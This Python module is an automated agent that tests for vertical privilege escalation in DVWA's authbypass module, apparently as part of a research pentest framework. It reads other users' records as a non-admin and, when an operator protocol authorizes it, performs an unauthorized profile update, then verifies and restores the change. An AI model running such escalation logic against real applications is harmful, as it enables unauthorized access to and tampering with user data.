"""Access Control Vertical Escalation agent with real HTTP execution."""

from __future__ import annotations

from foundation.discovery import open_method_session, close_method_session, method_probe_reuse

import json
import logging
import re
from hashlib import sha256
from typing import Any, Mapping

from agents.agent_telemetry import exploit_event, probe_event
from foundation.http_client import http_accounted
from agents.state_utils import agent_visit_gate, candidate_payloads_for_stage, make_update, merge_probe_observations, normalize_security_level, previously_executed_exploit_payloads, visit_block_update
from core.state import ExploitationState, MODULE_TO_KG_NODE
from foundation.session_manager import DVWASession, open_configured_principal_session, session_fingerprint
from foundation.verifier import Verifier
from agents.access_control.session import permission_evidence_fields, user_object_id

logger = logging.getLogger(__name__)

AGENT_ID = "ac_vertical_escalation"
MODULE_PATH = "/vulnerabilities/authbypass/get_user_data.php"
UPDATE_PATH = "/vulnerabilities/authbypass/change_user_details.php"
_PROBE_OBSERVATION_KEY = "role_based_access_present"
_MAX_UPDATE_FIELD_LENGTH = 15
_OBJECT_ID = re.compile(r"(?:^|\buserId\s*=\s*)(\d+)\b", re.IGNORECASE)

# Signals indicating admin-level access or role logic flaw (probe stage)
# Broader than _EXPLOIT_SIGNALS: matches any admin-user data in response.
_ADMIN_SIGNALS = [
    "admin panel", "administration",
    "config", "setup", "database setup",
    "first name: admin", "surname: admin",
    "user id: 1", "user id : 1", "id: 1", "id : 1",
]

# Signals for successful privilege escalation (exploit stage)
# Require explicit admin-user data patterns, not just generic "admin" text.
_EXPLOIT_SIGNALS = [
    "welcome admin", "admin panel",
    "first name: admin", "surname: admin",
    "user id: 1", "user id : 1",
    "id: 1", "id : 1",
]


@http_accounted(role="detection_control", method=AGENT_ID)
def _probe_preconditions(
    session: DVWASession, payloads: list[str], already_tried: set[str]
) -> tuple[bool, list[str], dict[str, bool], list[dict]]:
    """Send safe local baselines; role applicability comes from matched controls.

    This probe can observe the non-admin session's own endpoint behaviour, but
    it cannot establish that a role boundary exists: an allowed read, a denial,
    a login redirect and an error page are indistinguishable without a matched
    known-admin reference under the frozen permission policy.  Applicability is
    therefore measured once during recon and carried in scoped observation
    facts; this function never invents a ``role_based_access_present`` fact.

    Returns (precondition_met, tried_payloads, observations, telemetry_events).
    """
    observations: dict[str, bool] = {}
    tried: list[str] = []
    events: list[dict] = []
    verifier = Verifier()
    pre_control_fingerprint = session_fingerprint(session)

    for payload in payloads:
        if payload in already_tried:
            continue
        candidate_id = getattr(payload, "candidate_id", None)
        tried.append(payload)
        try:
            test_id = payload.strip()
            resp = session.get(MODULE_PATH, params={"userId": test_id})
            events.append(probe_event(AGENT_ID, f"userId={test_id}", resp.status_code, False,
                endpoint=MODULE_PATH, response=resp,
                control_id=getattr(payload, "control_id", None)))
            events[-1]["payload"].update(permission_evidence_fields(session, session._principal_id,
                session._initial_session_fingerprint, object_id=user_object_id(test_id)))
            events[-1]["payload"]["pre_control_session_fingerprint"] = pre_control_fingerprint
        except Exception as exc:
            logger.warning("[%s] PROBE request failed: %s", AGENT_ID, exc)
            events.append(probe_event(AGENT_ID, f"userId={test_id}", None, False,
                control_id=getattr(payload, "control_id", None)))

    return False, tried, observations, events


def _update_protocol(state: Mapping[str, Any]) -> dict[str, Any] | None:
    """Return the frozen operator protocol that declares a bounded update."""
    for source in state.get("scoring_oracles", []) or []:
        document = source.get("document") if isinstance(source, Mapping) else None
        protocol = document.get("oracle_protocol") if isinstance(document, Mapping) else None
        if not isinstance(protocol, Mapping) or protocol.get("enabled") is not True:
            continue
        if protocol.get("kind") != "dvwa_candidate_permission":
            continue
        actions = protocol.get("actions")
        if isinstance(actions, list) and "update" in actions:
            return dict(protocol)
    return None


def _update_protocol_authorized(state: Mapping[str, Any]) -> bool:
    """Whether the frozen operator protocol permits a bounded update action."""
    return _update_protocol(state) is not None


def _protected_update_objects(state: Mapping[str, Any]) -> set[str]:
    """Return only the declared protected objects an update may target."""
    protocol = _update_protocol(state) or {}
    protected = protocol.get("protected_user_ids")
    if not isinstance(protected, list):
        protected = [protocol.get("protected_user_id")] if protocol.get("protected_user_id") else []
    return {str(value) for value in protected
            if isinstance(value, str) and value.isdecimal()}


def _object_id_from_payload(payload: Any) -> str | None:
    match = _OBJECT_ID.search(str(payload or "").strip())
    return match.group(1) if match else None


def _response_sha256(response) -> str:
    return sha256(str(getattr(response, "text", "")).encode()).hexdigest()


def _json_record(response) -> dict | None:
    try:
        decoded = json.loads(str(getattr(response, "text", "")))
    except (TypeError, ValueError):
        return None
    return decoded if isinstance(decoded, dict) else None


def _record_for(response, user_id: str) -> dict | None:
    try:
        decoded = json.loads(str(getattr(response, "text", "")))
    except (TypeError, ValueError):
        return None
    rows = decoded if isinstance(decoded, list) else [decoded] if isinstance(decoded, dict) else []
    return next((row for row in rows if isinstance(row, dict)
                 and str(row.get("user_id", row.get("userId", row.get("id", "")))) == str(user_id)), None)


def _update_succeeded(response) -> bool:
    return getattr(response, "status_code", None) == 200 and (_json_record(response) or {}).get("result") == "ok"


def _attempt_update(session: DVWASession, target_url: str, level: str, user_id: str,
                    candidate_id: str | None) -> dict[str, Any]:
    """Perform one bounded unauthorized update, prove its effect and restore it.

    The documented high-level weakness is the unprotected
    ``change_user_details.php`` handler: a non-admin session can update another
    user's stored names. Verification uses a separate configured-admin session
    before, after and after restoration. Any failed restoration is retried once
    and leaves the candidate unconfirmed rather than claiming a mutation.
    """
    administrator = None
    update_response = None
    marker = "t" + sha256(f"{candidate_id}:{user_id}:{session_fingerprint(session)}".encode()).hexdigest()[:12]
    marker = marker[:_MAX_UPDATE_FIELD_LENGTH]
    evidence: dict[str, Any] = {
        "endpoint": UPDATE_PATH,
        "update_effect_verified": False,
        "restoration_verified": False,
        "pre_update_response_sha256": None,
        "post_update_response_sha256": None,
        "restored_response_sha256": None,
        "update_error": None,
    }
    try:
        administrator, principal, _ = open_configured_principal_session(target_url, level)
        if principal != "admin":
            evidence["update_error"] = "admin_reference_unavailable"
            return evidence
        before = administrator.get(MODULE_PATH, params={"userId": user_id})
        original = _record_for(before, user_id)
        evidence["pre_update_response_sha256"] = _response_sha256(before)
        if not original or not isinstance(original.get("first_name"), str) or not isinstance(original.get("surname"), str):
            evidence["update_error"] = "original_record_unavailable"
            return evidence

        update_response = session.post_json(UPDATE_PATH, {
            "id": user_id, "first_name": marker, "surname": marker})
        evidence["response"] = update_response
        evidence["post_update_response_sha256"] = _response_sha256(update_response)
        if not _update_succeeded(update_response):
            evidence["update_error"] = "unauthorized_update_not_accepted"
            return evidence

        after = administrator.get(MODULE_PATH, params={"userId": user_id})
        changed = _record_for(after, user_id)
        evidence["update_effect_verified"] = bool(
            changed
            and changed.get("first_name") == marker
            and changed.get("surname") == marker
        )
        evidence["post_update_read_sha256"] = _response_sha256(after)

        restore = administrator.post_json(UPDATE_PATH, {
            "id": user_id,
            "first_name": original["first_name"],
            "surname": original["surname"],
        })
        restored = _record_for(administrator.get(MODULE_PATH, params={"userId": user_id}), user_id)
        evidence["restored_response_sha256"] = _response_sha256(restore)
        evidence["restoration_verified"] = bool(
            _update_succeeded(restore)
            and restored
            and restored.get("first_name") == original["first_name"]
            and restored.get("surname") == original["surname"]
        )
        if not evidence["restoration_verified"]:
            # One bounded retry keeps a transient failure from leaving the
            # fixture mutated; the evidence still records whether it succeeded.
            retry = administrator.post_json(UPDATE_PATH, {
                "id": user_id,
                "first_name": original["first_name"],
                "surname": original["surname"],
            })
            restored = _record_for(administrator.get(MODULE_PATH, params={"userId": user_id}), user_id)
            evidence["restored_response_sha256"] = _response_sha256(retry)
            evidence["restoration_verified"] = bool(
                _update_succeeded(retry)
                and restored
                and restored.get("first_name") == original["first_name"]
                and restored.get("surname") == original["surname"]
            )
        if not evidence["update_effect_verified"]:
            evidence["update_error"] = "update_effect_not_observed"
        elif not evidence["restoration_verified"]:
            evidence["update_error"] = "update_restoration_not_verified"
        return evidence
    except Exception as exc:
        evidence["update_error"] = f"{type(exc).__name__}: {exc}"
        return evidence
    finally:
        if administrator is not None:
            administrator.close()


@http_accounted(phase="method", role="candidate", method=AGENT_ID)
def _attempt_exploit(
    session: DVWASession, payloads: list[str], already_tried: set[str], *,
    target_url: str = "", security_level: str = "low", allow_update: bool = False,
    protected_update_ids: set[str] | None = None,
) -> tuple[list[str], list[str], list[dict]]:
    """Confirm vertical escalation. Returns (tried, confirmed_vulns, events)."""
    tried: list[str] = []
    events: list[dict] = []
    confirmed: list[str] = []

    for payload in payloads:
        if payload in already_tried:
            continue
        candidate_id = getattr(payload, "candidate_id", None)
        tried.append(payload)
        try:
            # Attempt to access admin user data
            test_id = str(payload).strip()
            resp = session.get(MODULE_PATH, params={"userId": test_id})
            try:
                decoded = json.loads(resp.text)
                records = decoded if isinstance(decoded, list) else [decoded] if isinstance(decoded, dict) else []
            except (TypeError, ValueError):
                records = []
            visible = resp.status_code == 200 and any(isinstance(record, dict)
                and str(record.get("user_id", record.get("userId", record.get("id", "")))) == test_id
                and (test_id != "1" or "admin" in " ".join(str(v) for v in record.values()).lower())
                for record in records)
            events.append(exploit_event(AGENT_ID, f"userId={test_id}", resp.status_code, visible,
                endpoint=MODULE_PATH, response=resp, candidate_id=candidate_id))
            events[-1]["payload"].update(permission_evidence_fields(session, session._principal_id,
                session._initial_session_fingerprint, object_id=user_object_id(test_id),
                consumed_source_evidence_id=getattr(session, "_consumed_source_evidence_id", None)))
            if visible:
                events[-1]["payload"].update(signal_detected=True, verification_status="confirmed",
                    verification_reason="verified_permission_candidate")

                confirmed.append(MODULE_TO_KG_NODE[AGENT_ID])
                break

            object_id = _object_id_from_payload(test_id)
            if (allow_update and security_level == "high" and object_id
                    and object_id in (protected_update_ids or set())):
                update = _attempt_update(session, target_url, security_level, object_id,
                                         str(candidate_id) if candidate_id else None)
                update_response = update.pop("response", None)
                if update_response is not None:
                    events.append(exploit_event(AGENT_ID, test_id, update_response.status_code,
                        bool(update["update_effect_verified"] and update["restoration_verified"]),
                        endpoint=UPDATE_PATH, response=update_response, candidate_id=candidate_id))
                    events[-1]["payload"].update(permission_evidence_fields(
                        session, session._principal_id, session._initial_session_fingerprint,
                        object_id=user_object_id(object_id), action="update",
                        consumed_source_evidence_id=getattr(session, "_consumed_source_evidence_id", None)))
                    events[-1]["payload"].update(update)
                    events[-1]["payload"].update(
                        signal_detected=bool(update["update_effect_verified"] and update["restoration_verified"]),
                        verification_status=("confirmed" if update["update_effect_verified"] and update["restoration_verified"]
                                             else "not_confirmed"),
                        verification_reason=("verified_permission_candidate"
                                             if update["update_effect_verified"] and update["restoration_verified"]
                                             else "verified_update_without_restoration"))
                    if update["update_effect_verified"] and update["restoration_verified"]:
                        confirmed.append(MODULE_TO_KG_NODE[AGENT_ID])
                        break
                    logger.warning("[%s] bounded update attempt failed: %s", AGENT_ID, update.get("update_error"))
                else:
                    logger.warning("[%s] bounded update attempt unavailable: %s", AGENT_ID, update.get("update_error"))
        except Exception as exc:
            logger.warning("[%s] EXPLOIT request failed: %s", AGENT_ID, exc)
            events.append(exploit_event(AGENT_ID, f"userId={payload}", None, False,
                candidate_id=candidate_id))

    return tried, confirmed, events

def ac_vertical_escalation_agent(state: ExploitationState) -> dict[str, Any]:
    """Execute validated candidates in the measured session and retain verifier evidence."""
    target_url = state.get("target_url", "")
    security_level = normalize_security_level(state.get("security_level"))

    if not target_url:
        return make_update(state=state, module_name=AGENT_ID, tried_payloads=[])
    visit_gate = agent_visit_gate(state, AGENT_ID)
    if not visit_gate["allow"]:
        return visit_block_update(state, AGENT_ID, stop=visit_gate["stop"], gate=visit_gate["gate"])

    session = None
    try:
        session = open_method_session(state, AGENT_ID)

        confirmed_vulns: list[str] = []
        achieved_outcomes: list[str] = []

        telemetry_events: list[dict[str, Any]] = []
        all_tried: list[str] = []
        observations: dict[str, bool] = {}

        probe_update, reuse_events = method_probe_reuse(state, AGENT_ID)
        telemetry_events.extend(reuse_events)

        all_exploit = candidate_payloads_for_stage(state, AGENT_ID, security_level, "exploit")
        exploit_done = previously_executed_exploit_payloads(
            state, AGENT_ID, state.get("selected_visit_id"))

        tried, confirmed, exploit_events = _attempt_exploit(
            session, all_exploit, exploit_done,
            target_url=target_url, security_level=security_level,
            allow_update=_update_protocol_authorized(state),
            protected_update_ids=_protected_update_objects(state),
        )
        all_tried.extend(tried)
        telemetry_events.extend(exploit_events)

        confirmed_vulns.extend(confirmed)


        update = make_update(
            state=state, module_name=AGENT_ID,
            tried_payloads=all_tried,
            confirmed_vulns=confirmed_vulns or None,
            achieved_outcomes=achieved_outcomes or None,
            telemetry_events=telemetry_events,
        )
        merge_probe_observations(update, probe_update, state, observations)
        return update
    except Exception as exc:
        logger.warning("[%s] Session or execution failed: %s", AGENT_ID, exc)
        return make_update(
            state=state, module_name=AGENT_ID, tried_payloads=[],
            failure_agents=[AGENT_ID],
            execution_error=exc,
        )
    finally:
        if session is not None:
            close_method_session(state, AGENT_ID, session)
